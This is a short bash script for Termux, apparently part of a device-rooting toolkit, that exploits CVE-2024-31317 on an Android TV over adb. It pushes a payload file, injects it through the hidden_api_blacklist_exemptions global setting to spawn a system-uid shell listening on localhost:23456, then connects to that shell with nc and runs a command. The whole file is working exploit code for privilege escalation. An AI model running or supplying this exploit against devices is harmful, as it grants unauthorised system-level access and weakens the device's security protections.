#!/data/data/com.termux/files/usr/bin/bash
# Pre-root helper: use CVE-2024-31317 to spawn a uid=1000 (system) shell on TV's
# localhost:23456. Requires authorized adb (WRITE_SECURE_SETTINGS).
# Usage: trigger_cve_2024_31317.sh [system|system_drmrpc] [adb_serial]
set -euo pipefail
cd "$(dirname "$0")/.."
VARIANT="${1:-system}"
ADB_SERIAL="${2:-${ADB_SERIAL:-192.168.1.155:5555}}"
case "$VARIANT" in
  system) PAYLOAD=cve-2024-31317/payload_system.txt ;;
  system_drmrpc) PAYLOAD=cve-2024-31317/payload_system_drmrpc.txt ;;
  *) echo "unknown variant: $VARIANT" >&2; exit 1 ;;
esac
adb -s "$ADB_SERIAL" push "$PAYLOAD" /data/local/tmp/cve_payload.txt
adb -s "$ADB_SERIAL" shell '
  am force-stop com.android.settings
  sleep 1
  settings put global hidden_api_blacklist_exemptions "$(cat /data/local/tmp/cve_payload.txt)"
  sleep 1
  am start -a android.settings.SETTINGS >/dev/null 2>&1
  sleep 8
  settings delete global hidden_api_blacklist_exemptions >/dev/null 2>&1
  echo "setting_after=[$(settings get global hidden_api_blacklist_exemptions)]"
  printf "id\nexit\n" | toybox nc -w 5 127.0.0.1 23456
'
